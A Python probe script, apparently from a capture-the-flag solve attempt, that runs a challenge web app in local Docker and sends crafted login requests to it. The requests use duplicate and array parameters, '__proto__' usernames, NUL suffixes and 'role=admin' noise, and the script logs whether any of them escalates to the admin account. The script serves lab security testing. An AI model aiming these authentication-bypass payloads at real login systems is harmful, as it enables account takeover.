#!/usr/bin/env python3
import http.client
import http.server
import json
import os
from pathlib import Path
import shutil
import socketserver
import sqlite3
import subprocess
import threading
import time


ATT = Path(__file__).resolve().parent
CHAL = ATT.parents[1]
OUT = ATT / "login_query_confusion_probe"
RUNTIME = OUT / "runtime"
IMAGE = "whcms-codex03-init:latest"
NAME = "whcms-codex05-login-confusion"
WEB_PORT = 18097
SIGNER_PORT = 19107
KNOWN_READER_HASH = "c060a96bb165008e8cc72c309ab4359e3f3e2951d460250fe1c4e34c74bf998f"


class ThreadingHTTPServer(socketserver.ThreadingMixIn, http.server.HTTPServer):
    daemon_threads = True
    allow_reuse_address = True


def reset_runtime():
    if OUT.exists():
        shutil.rmtree(OUT)
    for sub in ["data", "config", "logs", "uploads", "run"]:
        (RUNTIME / sub).mkdir(parents=True, exist_ok=True)
    src = CHAL / "solve" / "attempt-codex-03" / "docker_runtime_samples" / "run-0"
    for rel in [
        "data/whcms.sqlite",
        "data/admin-note.txt",
        "config/uov_meta.json",
        "config/uov_public.bin",
        "logs/uov-selftest.log",
        "run/uov_private.json",
        "run/signer_secret",
    ]:
        shutil.copy2(src / rel, RUNTIME / rel)
    db = sqlite3.connect(RUNTIME / "data" / "whcms.sqlite")
    db.execute("update users set password_hash=? where username='reader'", (KNOWN_READER_HASH,))
    db.commit()
    db.close()
    for p in OUT.rglob("*"):
        try:
            os.chmod(p, 0o777 if p.is_dir() else 0o666)
        except OSError:
            pass


def start_fake_signer(log):
    class Handler(http.server.BaseHTTPRequestHandler):
        def do_POST(self):
            n = int(self.headers.get("content-length", "0") or "0")
            body = self.rfile.read(n)
            rec = {"path": self.path, "body_raw": body.decode("utf-8", "replace")}
            try:
                rec["body_json"] = json.loads(body)
            except Exception:
                rec["body_json"] = None
            log.append(rec)
            data = json.dumps({"token": "FAKE.TOKEN"}).encode()
            self.send_response(200)
            self.send_header("content-type", "application/json")
            self.send_header("content-length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)

        def log_message(self, *_args):
            return

    srv = ThreadingHTTPServer(("127.0.0.1", SIGNER_PORT), Handler)
    th = threading.Thread(target=srv.serve_forever, daemon=True)
    th.start()
    return srv


def start_web():
    subprocess.run(["docker", "rm", "-f", NAME], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    sh = "set -euo pipefail; chown -R whcms:whcms /app/data /app/config /app/logs /app/uploads /run/whcms; gosu whcms /app/bin/whcms-web"
    cmd = [
        "docker", "run", "--name", NAME, "--rm", "--platform", "linux/amd64",
        "--add-host", "host.docker.internal:host-gateway",
        "-p", f"127.0.0.1:{WEB_PORT}:3000",
        "-v", f"{RUNTIME / 'data'}:/app/data",
        "-v", f"{RUNTIME / 'config'}:/app/config",
        "-v", f"{RUNTIME / 'logs'}:/app/logs",
        "-v", f"{RUNTIME / 'uploads'}:/app/uploads",
        "-v", f"{RUNTIME / 'run'}:/run/whcms",
        "-e", f"SIGNER_URL=http://host.docker.internal:{SIGNER_PORT}",
        "--entrypoint", "/bin/bash",
        IMAGE,
        "-lc",
        sh,
    ]
    return subprocess.Popen(cmd, stdout=(OUT / "web.stdout").open("wb"), stderr=(OUT / "web.stderr").open("wb"))


def web_request(path, cookie=None):
    headers = {}
    if cookie:
        headers["Cookie"] = cookie
    conn = http.client.HTTPConnection("127.0.0.1", WEB_PORT, timeout=6)
    conn.request("GET", path, headers=headers)
    resp = conn.getresponse()
    data = resp.read()
    out = {
        "status": resp.status,
        "headers": {k.lower(): v for k, v in resp.getheaders()},
        "body_head": data[:300].decode("utf-8", "replace"),
    }
    conn.close()
    return out


def wait_ready():
    for _ in range(80):
        try:
            if web_request("/")["status"] in (200, 302):
                return True
        except Exception:
            pass
        time.sleep(0.25)
    return False


def main():
    reset_runtime()
    signer_log = []
    signer = start_fake_signer(signer_log)
    proc = start_web()
    result = {"cases": []}
    cases = [
        ("baseline_reader", "/login?username=reader&password=readerpw"),
        ("dupe_user_reader_last", "/login?username=whale&username=reader&password=readerpw"),
        ("dupe_user_whale_last", "/login?username=reader&username=whale&password=readerpw"),
        ("dupe_pass_reader_last", "/login?username=reader&password=wrong&password=readerpw"),
        ("dupe_pass_wrong_last", "/login?username=reader&password=readerpw&password=wrong"),
        ("array_user", "/login?username[]=reader&password=readerpw"),
        ("array_pass", "/login?username=reader&password[]=readerpw"),
        ("nested_user", "/login?username[name]=reader&password=readerpw"),
        ("proto_user", "/login?username=__proto__&password=readerpw"),
        ("constructor_user", "/login?username=constructor&password=readerpw"),
        ("jsonish_user", "/login?username={\"toString\":\"reader\"}&password=readerpw"),
        ("nul_suffix_user", "/login?username=reader%00whale&password=readerpw"),
        ("space_suffix_user", "/login?username=reader%20&password=readerpw"),
        ("encoded_reader", "/login?username=%72%65%61%64%65%72&password=readerpw"),
        ("role_noise", "/login?username=reader&password=readerpw&role=admin&id=1"),
        ("sid_noise", "/login?username=reader&password=readerpw&sid=whale"),
    ]
    try:
        if not wait_ready():
            raise RuntimeError("web not ready")
        for label, path in cases:
            before = len(signer_log)
            login = web_request(path)
            cookie = login["headers"].get("set-cookie", "").split(";", 1)[0]
            dash = None
            calls = []
            if cookie.startswith("sid="):
                dash = web_request("/dashboard", cookie=cookie)
                calls = signer_log[before:]
            result["cases"].append({
                "label": label,
                "path": path,
                "login": login,
                "cookie": cookie,
                "dashboard": dash,
                "signer_calls": calls,
            })
    finally:
        subprocess.run(["docker", "rm", "-f", NAME], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        if proc.poll() is None:
            proc.kill()
        signer.shutdown()
    (OUT / "result.json").write_text(json.dumps(result, indent=2) + "\n")
    summary = {
        "accepted": [
            {
                "label": c["label"],
                "cookie_prefix": c["cookie"][:12],
                "signer_bodies": [x.get("body_json") for x in c["signer_calls"]],
            }
            for c in result["cases"] if c["cookie"].startswith("sid=")
        ],
        "admin_bodies": [
            {"label": c["label"], "body": x.get("body_json")}
            for c in result["cases"] for x in c["signer_calls"]
            if x.get("body_json", {}).get("username") == "whale" or x.get("body_json", {}).get("role") == "admin"
        ],
    }
    (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
    print(json.dumps(summary, indent=2))


if __name__ == "__main__":
    main()
